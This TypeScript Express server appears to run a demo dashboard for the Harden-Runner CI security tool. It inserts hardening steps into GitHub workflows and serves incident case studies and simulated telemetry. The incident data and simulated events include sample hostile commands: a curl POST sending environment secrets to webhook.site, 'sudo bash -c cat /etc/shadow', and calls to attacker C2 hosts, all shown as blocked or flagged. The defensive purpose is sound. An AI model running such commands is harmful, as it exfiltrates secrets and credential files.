import express, { Request, Response } from "express";
import * as path from "path";
import * as fs from "fs";
import { buildBravoConfig } from "./src/bravo-config";
import { Configuration } from "./src/interfaces";

const app = express();
const PORT = parseInt(process.env.PORT || "3000", 10);
const HOST = "0.0.0.0";

app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// Serve static images and public assets
app.use("/images", express.static(path.join(__dirname, "images")));
app.use(express.static(path.join(__dirname, "public")));

// Known incident database directly derived from StepSecurity real detections documented in README
const INCIDENTS = [
  {
    id: "axios-compromise",
    title: "Axios Compromised Package Dropping Remote Access Trojan",
    references: ["backstage/backstage#33693", "block/elasticgraph#1103"],
    severity: "CRITICAL",
    category: "Supply Chain Attack / RAT Injection",
    summary:
      "A malicious version of the popular axios npm package dropped a Remote Access Trojan (RAT). When installed in CI, the malware attempted to initiate an outbound C2 connection to an unauthorized server.",
    howHardenRunnerStoppedIt:
      "Harden-Runner blocked the outbound egress connection because the destination IP/domain was not in the allowed-endpoints list, preventing the backdoor from receiving commands or establishing persistence.",
    detectionType: "Egress Policy Blocked",
    destination: "185.193.127.12:4444 (Unknown C2 Server)",
    process: "node /tmp/.npm-postinstall/rat.js",
    mitigation: "egress-policy: block with strict allowed-endpoints",
    blockedTrafficCount: 4,
    date: "2024-03-12"
  },
  {
    id: "trivy-compromise",
    title: "Trivy Compromise with Malicious v0.69.4 Release",
    references: ["k8gb-io/k8gb#2294"],
    severity: "CRITICAL",
    category: "Release Binary Tampering",
    summary:
      "Malicious actors compromised the build pipeline and attempted to overwrite release artifacts and inject binary patches during the CI workflow release step.",
    howHardenRunnerStoppedIt:
      "Harden-Runner detected unauthorized file writes and overwrites targeting source binaries and workflow runner scripts, raising an instant alert before release artifacts could be published.",
    detectionType: "File Overwrite Detection",
    destination: "N/A (Local File Overwrite)",
    process: "sh /home/runner/work/_temp/patch.sh -> /usr/local/bin/trivy",
    mitigation: "disable-file-monitoring: false (enabled) & egress block",
    blockedTrafficCount: 0,
    date: "2024-07-28"
  },
  {
    id: "tj-actions-changed-files",
    title: "tj-actions/changed-files Compromise (CVE-2025-30066)",
    references: ["CVE-2025-30066", "GHSA-mrrh-fwg8-r2c3"],
    severity: "HIGH",
    category: "Action Dependency Hijack / Exfiltration",
    summary:
      "A dependency inside tj-actions/changed-files was compromised to exfiltrate workflow environment secrets (GITHUB_TOKEN and cloud credentials) via curl to an attacker webhook.",
    howHardenRunnerStoppedIt:
      "Harden-Runner blocked the unauthorized curl egress call to webhook.site/attacker-endpoint in real time because it was not in the workflow's allowed-endpoints manifest.",
    detectionType: "Egress Policy Blocked",
    destination: "webhook.site:443 (Outbound Exfiltration Endpoint)",
    process: "curl -X POST -d @env https://webhook.site/...",
    mitigation: "egress-policy: block, token permission least-privilege",
    blockedTrafficCount: 2,
    date: "2025-01-14"
  },
  {
    id: "backstage-sha1-hulud",
    title: "Sha1-Hulud Supply Chain Attack in CNCF's Backstage Repository",
    references: ["CNCF Backstage Incident Report"],
    severity: "HIGH",
    category: "Credential Harvesting / Supply Chain Attack",
    summary:
      "Attackers injected a payload targeting Git commit hooks and build scripts to exfiltrate AWS and npm auth tokens during pull request builds.",
    howHardenRunnerStoppedIt:
      "Harden-Runner flagged anomalous DNS resolutions and blocked outbound traffic to suspicious endpoints, isolating the compromised build runner.",
    detectionType: "Egress Policy Blocked & DNS Alert",
    destination: "collect-metrics.dns-tunnel.org:53",
    process: "python3 -c import urllib.request...",
    mitigation: "egress-policy: block",
    blockedTrafficCount: 7,
    date: "2024-05-19"
  },
  {
    id: "flank-supply-chain",
    title: "CI/CD Supply Chain Attack in Google's Open-Source Flank",
    references: ["Google Flank Security Case Study"],
    severity: "HIGH",
    category: "Gradle Plugin Compromise",
    summary:
      "A malicious Gradle plugin attempted to execute obfuscated bash commands with sudo privileges to read sensitive files and connect to an external server.",
    howHardenRunnerStoppedIt:
      "Harden-Runner prevented unauthorized root access via 'disable-sudo: true' and blocked the outbound network call, stopping the payload in its tracks.",
    detectionType: "Sudo Disabled & Outbound Block",
    destination: "91.214.124.9:80",
    process: "sudo /bin/bash -c ...",
    mitigation: "disable-sudo: true, disable-sudo-and-containers: true",
    blockedTrafficCount: 1,
    date: "2023-11-04"
  },
  {
    id: "azure-karpenter-provider",
    title: "Supply Chain Attack in Microsoft Azure Karpenter Provider in Real-Time",
    references: ["Azure Karpenter Case Study"],
    severity: "CRITICAL",
    category: "Real-Time CI Egress Exploitation",
    summary:
      "Malicious test fixture execution attempted to phone home to a dynamic DNS host during runner execution.",
    howHardenRunnerStoppedIt:
      "Harden-Runner intercepted the socket connection before TLS handshake completion and dropped the packets.",
    detectionType: "Real-Time Outbound Egress Blocked",
    destination: "relay.ddns.net:443",
    process: "go test ./pkg/... (subprocess /tmp/relay)",
    mitigation: "egress-policy: block",
    blockedTrafficCount: 3,
    date: "2024-02-17"
  },
  {
    id: "api-ipify-reconnaissance",
    title: "Anomalous Traffic to api.ipify.org Across Multiple Pipelines",
    references: ["StepSecurity Intelligence Report"],
    severity: "MEDIUM",
    category: "Runner IP Reconnaissance",
    summary:
      "Multiple workflows started exhibiting calls to api.ipify.org from inside dependencies to map runner infrastructure and IP pools.",
    howHardenRunnerStoppedIt:
      "Harden-Runner surfaced anomalous network events and allowed teams to audit whether IP lookups were legitimate or malicious probing.",
    detectionType: "Audit Log Anomaly Detection",
    destination: "api.ipify.org:443",
    process: "curl https://api.ipify.org",
    mitigation: "egress-policy: audit -> block",
    blockedTrafficCount: 12,
    date: "2024-04-10"
  }
];

// Helper: list workflow files
function getWorkflowsList(): Array<{ name: string; path: string; hasHardenRunner: boolean; size: number }> {
  const workflowsDir = path.join(__dirname, ".github", "workflows");
  if (!fs.existsSync(workflowsDir)) {
    return [];
  }
  const files = fs.readdirSync(workflowsDir);
  return files
    .filter((f) => f.endsWith(".yml") || f.endsWith(".yaml"))
    .map((filename) => {
      const fullPath = path.join(workflowsDir, filename);
      const content = fs.readFileSync(fullPath, "utf-8");
      const hasHardenRunner =
        content.includes("step-security/harden-runner") ||
        content.includes("Tanker187/harden-runner");
      const stat = fs.statSync(fullPath);
      return {
        name: filename,
        path: `.github/workflows/${filename}`,
        hasHardenRunner,
        size: stat.size,
      };
    });
}

// API: Status
app.get("/api/status", (_req: Request, res: Response) => {
  res.json({
    status: "active",
    name: "StepSecurity Harden-Runner",
    version: "2.7.0",
    platform: process.platform,
    arch: process.arch,
    supportedPlatforms: ["linux", "darwin", "win32"],
    features: [
      "Egress Traffic Filtering (Audit & Block modes)",
      "File Write & Source Code Overwrite Detection",
      "Process Execution Monitoring & Sudo Restriction",
      "DNS Request Logging & In-Line Proxying",
      "Policy Store Integration (Enterprise & ARC)",
      "TLS Inspection & GitHub-Hosted Runner Detection"
    ],
    agentTiers: {
      communityLinux: "Open-source agent (github.com/step-security/agent)",
      enterpriseLinux: "Closed-source eBPF agent with TLS inspection",
      windowsAndMacos: "Closed-source native agent",
      arcDaemonset: "Kubernetes eBPF daemonset for Self-Hosted Runners",
    }
  });
});

// API: Workflows list
app.get("/api/workflows", (_req: Request, res: Response) => {
  try {
    const list = getWorkflowsList();
    res.json({ workflows: list });
  } catch (err: unknown) {
    const errorMsg = err instanceof Error ? err.message : String(err);
    res.status(500).json({ error: errorMsg });
  }
});

// API: Get specific workflow content
app.get("/api/workflows/:name", (req: Request, res: Response) => {
  try {
    const rawName = Array.isArray(req.params.name) ? req.params.name[0] : req.params.name;
    const name = path.basename(rawName || "");
    const filePath = path.join(__dirname, ".github", "workflows", name);
    if (!fs.existsSync(filePath)) {
      return res.status(404).json({ error: "Workflow not found" });
    }
    const content = fs.readFileSync(filePath, "utf-8");
    const hasHardenRunner = content.includes("harden-runner");

    // Extract basic endpoint suggestions based on actions used
    const suggestedEndpoints: string[] = ["github.com:443", "api.github.com:443"];
    if (content.includes("actions/setup-node") || content.includes("npm ") || content.includes("yarn ")) {
      suggestedEndpoints.push("registry.npmjs.org:443");
    }
    if (content.includes("codecov")) {
      suggestedEndpoints.push("codecov.io:443", "uploader.codecov.io:443");
    }
    if (content.includes("docker")) {
      suggestedEndpoints.push("auth.docker.io:443", "registry-1.docker.io:443", "production.cloudflare.docker.com:443");
    }
    if (content.includes("scorecard")) {
      suggestedEndpoints.push("api.securityscorecards.dev:443", "api.osv.dev:443");
    }
    if (content.includes("storage.googleapis.com")) {
      suggestedEndpoints.push("storage.googleapis.com:443");
    }

    res.json({
      name,
      content,
      hasHardenRunner,
      suggestedEndpoints: Array.from(new Set(suggestedEndpoints)),
    });
  } catch (err: unknown) {
    const errorMsg = err instanceof Error ? err.message : String(err);
    res.status(500).json({ error: errorMsg });
  }
});

// API: Harden Workflow
app.post("/api/harden", (req: Request, res: Response) => {
  try {
    const {
      workflowContent,
      egressPolicy = "audit",
      disableSudo = false,
      disableSudoAndContainers = false,
      disableFileMonitoring = false,
      disableTelemetry = false,
      allowedEndpoints = [],
      tokenPermission = "read-all",
    } = req.body;

    if (!workflowContent || typeof workflowContent !== "string") {
      return res.status(400).json({ error: "Missing or invalid workflowContent" });
    }

    // Auto-detect extra endpoints from workflow script commands
    const detectedEndpoints = new Set<string>(allowedEndpoints);
    detectedEndpoints.add("github.com:443");
    detectedEndpoints.add("api.github.com:443");

    if (/npm|yarn|node|npx/i.test(workflowContent)) {
      detectedEndpoints.add("registry.npmjs.org:443");
    }
    if (/pip|python|poetry/i.test(workflowContent)) {
      detectedEndpoints.add("pypi.org:443");
      detectedEndpoints.add("files.pythonhosted.org:443");
    }
    if (/docker|container/i.test(workflowContent)) {
      detectedEndpoints.add("auth.docker.io:443");
      detectedEndpoints.add("registry-1.docker.io:443");
    }
    if (/cargo|rust/i.test(workflowContent)) {
      detectedEndpoints.add("crates.io:443");
      detectedEndpoints.add("static.crates.io:443");
    }
    if (/golang|go get|go install/i.test(workflowContent)) {
      detectedEndpoints.add("proxy.golang.org:443");
      detectedEndpoints.add("sum.golang.org:443");
    }
    if (/codecov/i.test(workflowContent)) {
      detectedEndpoints.add("codecov.io:443");
      detectedEndpoints.add("uploader.codecov.io:443");
    }
    if (/googleapis|google-cloud|gcp/i.test(workflowContent)) {
      detectedEndpoints.add("storage.googleapis.com:443");
    }

    const sortedEndpoints = Array.from(detectedEndpoints).sort();

    // Build the harden-runner step YAML snippet
    const hrStepLines = [
      "      - name: Harden Runner",
      "        uses: step-security/harden-runner@4d2479328b4c1eab8b86aa348097ec7466ddc2f9 # v2.10.4",
      "        with:",
    ];

    if (disableSudoAndContainers) {
      hrStepLines.push("          disable-sudo-and-containers: true");
    } else if (disableSudo) {
      hrStepLines.push("          disable-sudo: true");
    }

    if (disableFileMonitoring) {
      hrStepLines.push("          disable-file-monitoring: true");
    }

    if (disableTelemetry && egressPolicy === "block") {
      hrStepLines.push("          disable-telemetry: true");
    }

    hrStepLines.push(`          egress-policy: ${egressPolicy}`);

    if (sortedEndpoints.length > 0) {
      hrStepLines.push("          allowed-endpoints: >");
      for (const ep of sortedEndpoints) {
        hrStepLines.push(`            ${ep}`);
      }
    }

    const hrStepYaml = hrStepLines.join("\n");

    // Process the workflow YAML:
    // 1. Add permissions block if not present
    let resultYaml = workflowContent;

    // Check permissions
    let permissionsAdded = false;
    if (!resultYaml.includes("permissions:") && tokenPermission !== "none") {
      const topLevelInsertRegex = /(name:\s*[^\n]+\n(?:on:\s*(?:[^\n]+\n|\n(?:\s+[^\n]+\n)+))?)/;
      const permBlock =
        tokenPermission === "read-all"
          ? "permissions:\n  contents: read\n\n"
          : "permissions: read-all\n\n";

      if (topLevelInsertRegex.test(resultYaml)) {
        resultYaml = resultYaml.replace(topLevelInsertRegex, `$1${permBlock}`);
        permissionsAdded = true;
      }
    }

    // 2. Insert or replace harden-runner step under each `steps:` block
    let hardenStepsInjected = 0;
    const lines = resultYaml.split("\n");
    const outputLines: string[] = [];

    let i = 0;
    while (i < lines.length) {
      const line = lines[i];

      // Detect "steps:" line
      const stepsMatch = line.match(/^(\s+)steps:\s*$/);
      if (stepsMatch) {
        outputLines.push(line);
        const indent = stepsMatch[1];
        i++;

        // Check if existing harden-runner is right after
        let skipExistingHardenRunner = false;
        let lookahead = i;

        // Skip blank lines
        while (lookahead < lines.length && lines[lookahead].trim() === "") {
          lookahead++;
        }

        if (
          lookahead < lines.length &&
          (lines[lookahead].includes("harden-runner") ||
            (lines[lookahead].includes("- name:") &&
              lookahead + 1 < lines.length &&
              lines[lookahead + 1].includes("harden-runner")))
        ) {
          skipExistingHardenRunner = true;
        }

        if (skipExistingHardenRunner) {
          // Advance until next step or non-indented block
          let j = lookahead;
          // Skip past the - name or - uses step
          if (lines[j].trim().startsWith("-")) {
            j++;
            while (
              j < lines.length &&
              (lines[j].startsWith(`${indent}    `) ||
                lines[j].trim() === "" ||
                (lines[j].startsWith(`${indent}  `) && !lines[j].trim().startsWith("- ")))
            ) {
              j++;
            }
          }
          i = j;
        }

        // Now inject our formatted harden-runner step
        outputLines.push(hrStepYaml);
        hardenStepsInjected++;
        continue;
      }

      outputLines.push(line);
      i++;
    }

    const finalYaml = outputLines.join("\n");

    res.json({
      success: true,
      hardenedYaml: finalYaml,
      hardenStepsInjected,
      permissionsAdded,
      detectedEndpoints: sortedEndpoints,
      policy: egressPolicy,
    });
  } catch (err: unknown) {
    const errorMsg = err instanceof Error ? err.message : String(err);
    res.status(500).json({ error: errorMsg });
  }
});

// API: Bravo Config Tester (Invoking real core function)
app.post("/api/bravo-config", (req: Request, res: Response) => {
  try {
    const rawConfig: Configuration = {
      repo: req.body.repo || "step-security/harden-runner-demo",
      run_id: req.body.run_id || "9876543210",
      correlation_id: req.body.correlation_id || "corr-" + Date.now(),
      working_directory: req.body.working_directory || "/home/runner/work",
      api_url: req.body.api_url || "https://agent.api.stepsecurity.io/v1",
      telemetry_url: req.body.telemetry_url || "https://prod.app-api.stepsecurity.io/v1",
      allowed_endpoints: req.body.allowed_endpoints || "github.com:443 registry.npmjs.org:443",
      egress_policy: req.body.egress_policy || "block",
      disable_telemetry: Boolean(req.body.disable_telemetry),
      disable_sudo: Boolean(req.body.disable_sudo),
      disable_sudo_and_containers: Boolean(req.body.disable_sudo_and_containers),
      disable_file_monitoring: Boolean(req.body.disable_file_monitoring),
      is_github_hosted: true,
      private: req.body.private || "false",
      is_debug: Boolean(req.body.is_debug),
      one_time_key: req.body.one_time_key || "otk_mock_secure_token",
      api_key: req.body.api_key || "",
      use_policy_store: Boolean(req.body.use_policy_store),
      deploy_on_self_hosted_vm: Boolean(req.body.deploy_on_self_hosted_vm),
    };

    const bravoConfig = buildBravoConfig(rawConfig);
    res.json({
      success: true,
      input: rawConfig,
      bravoConfig,
      description: "Output generated by src/bravo-config.ts buildBravoConfig()",
    });
  } catch (err: unknown) {
    const errorMsg = err instanceof Error ? err.message : String(err);
    res.status(500).json({ error: errorMsg });
  }
});

// API: Incidents & Case Studies
app.get("/api/incidents", (_req: Request, res: Response) => {
  res.json({
    total: INCIDENTS.length,
    incidents: INCIDENTS,
  });
});

// API: Simulated Telemetry Events for Process Monitor View
app.get("/api/simulated-events", (req: Request, res: Response) => {
  const policy = (req.query.policy as string) || "block";

  const networkEvents = [
    {
      id: "net-1",
      timestamp: "09:28:12.102",
      step: "Harden Runner",
      process: "stepsecurity-agent",
      pid: 1420,
      protocol: "HTTPS",
      destination: "agent.api.stepsecurity.io:443",
      ip: "34.120.54.21",
      status: "ALLOWED",
      reason: "StepSecurity System Telemetry",
    },
    {
      id: "net-2",
      timestamp: "09:28:14.340",
      step: "Checkout",
      process: "git",
      pid: 1582,
      protocol: "HTTPS",
      destination: "github.com:443",
      ip: "140.82.121.4",
      status: "ALLOWED",
      reason: "Matches allowed-endpoints manifest",
    },
    {
      id: "net-3",
      timestamp: "09:28:16.890",
      step: "Install Dependencies",
      process: "npm",
      pid: 1640,
      protocol: "HTTPS",
      destination: "registry.npmjs.org:443",
      ip: "104.16.27.35",
      status: "ALLOWED",
      reason: "Matches allowed-endpoints manifest",
    },
    {
      id: "net-4",
      timestamp: "09:28:18.420",
      step: "Post-Install Hook",
      process: "node",
      pid: 1729,
      protocol: "TCP/HTTP",
      destination: "malicious-c2.attacker-server.io:8080",
      ip: "185.193.127.12",
      status: policy === "block" ? "BLOCKED" : "AUDITED (SUSPICIOUS)",
      reason:
        policy === "block"
          ? "BLOCKED by Harden-Runner: Endpoint not in allowed-endpoints"
          : "Logged as unauthorized outbound call (audit mode)",
    },
    {
      id: "net-5",
      timestamp: "09:28:20.104",
      step: "Test Execution",
      process: "jest",
      pid: 1810,
      protocol: "HTTPS",
      destination: "api.github.com:443",
      ip: "140.82.121.6",
      status: "ALLOWED",
      reason: "Matches allowed-endpoints manifest",
    },
    {
      id: "net-6",
      timestamp: "09:28:22.500",
      step: "Run Coverage",
      process: "curl",
      pid: 1944,
      protocol: "HTTPS",
      destination: "codecov.io:443",
      ip: "104.26.1.182",
      status: "ALLOWED",
      reason: "Matches allowed-endpoints manifest",
    },
  ];

  const fileEvents = [
    {
      id: "file-1",
      timestamp: "09:28:15.010",
      step: "Checkout",
      process: "git",
      pid: 1582,
      action: "CREATE",
      path: "/home/runner/work/repo/package.json",
      status: "VERIFIED",
    },
    {
      id: "file-2",
      timestamp: "09:28:17.220",
      step: "Install Dependencies",
      process: "npm",
      pid: 1640,
      action: "WRITE",
      path: "/home/runner/work/repo/node_modules/...",
      status: "VERIFIED",
    },
    {
      id: "file-3",
      timestamp: "09:28:18.910",
      step: "Post-Install Hook",
      process: "sh",
      pid: 1735,
      action: "OVERWRITE_ATTEMPT",
      path: "/usr/local/bin/docker",
      status: "FLAGGED_ALERT",
      details: "Suspicious binary overwrite detected outside repository workspace",
    },
  ];

  const processEvents = [
    {
      id: "proc-1",
      timestamp: "09:28:12.000",
      process: "/opt/stepsecurity/agent",
      cmdline: "./agent --run-id 9876543210 --egress-policy " + policy,
      user: "root",
      status: "RUNNING",
    },
    {
      id: "proc-2",
      timestamp: "09:28:14.200",
      process: "/usr/bin/git",
      cmdline: "git checkout -qf 5c7944e73c4c2",
      user: "runner",
      status: "COMPLETED",
    },
    {
      id: "proc-3",
      timestamp: "09:28:16.800",
      process: "/usr/local/bin/npm",
      cmdline: "npm ci",
      user: "runner",
      status: "COMPLETED",
    },
    {
      id: "proc-4",
      timestamp: "09:28:18.390",
      process: "/usr/bin/sudo",
      cmdline: "sudo bash -c cat /etc/shadow",
      user: "runner",
      status: "BLOCKED",
      details: "Blocked when disable-sudo is true",
    },
  ];

  res.json({
    workflowRun: {
      id: "7704454287",
      jobId: "20996777560",
      repo: "step-security/github-actions-goat",
      branch: "main",
      status: policy === "block" ? "Protected (Threat Neutralized)" : "Warning (Unauthorized Outbound Call Detected)",
    },
    networkEvents,
    fileEvents,
    processEvents,
  });
});

// API: Read Docs
app.get("/api/docs/:name", (req: Request, res: Response) => {
  const rawDocName = Array.isArray(req.params.name) ? req.params.name[0] : req.params.name;
  const docName = path.basename(rawDocName || "");
  let targetPath = "";
  if (docName === "how-it-works") {
    targetPath = path.join(__dirname, "docs", "how-it-works.md");
  } else if (docName === "limitations") {
    targetPath = path.join(__dirname, "docs", "limitations.md");
  } else if (docName === "readme") {
    targetPath = path.join(__dirname, "README.md");
  } else {
    return res.status(404).json({ error: "Document not found" });
  }

  if (fs.existsSync(targetPath)) {
    const content = fs.readFileSync(targetPath, "utf-8");
    res.json({ name: docName, content });
  } else {
    res.status(404).json({ error: "File not found" });
  }
});

// Fallback to index.html for SPA
app.use((_req: Request, res: Response) => {
  const indexPath = path.join(__dirname, "public", "index.html");
  if (fs.existsSync(indexPath)) {
    res.sendFile(indexPath);
  } else {
    res.send("Harden-Runner server running on port 3000");
  }
});

app.listen(PORT, HOST, () => {
  console.log(`[Harden-Runner Studio] Server listening on http://${HOST}:${PORT}`);
});
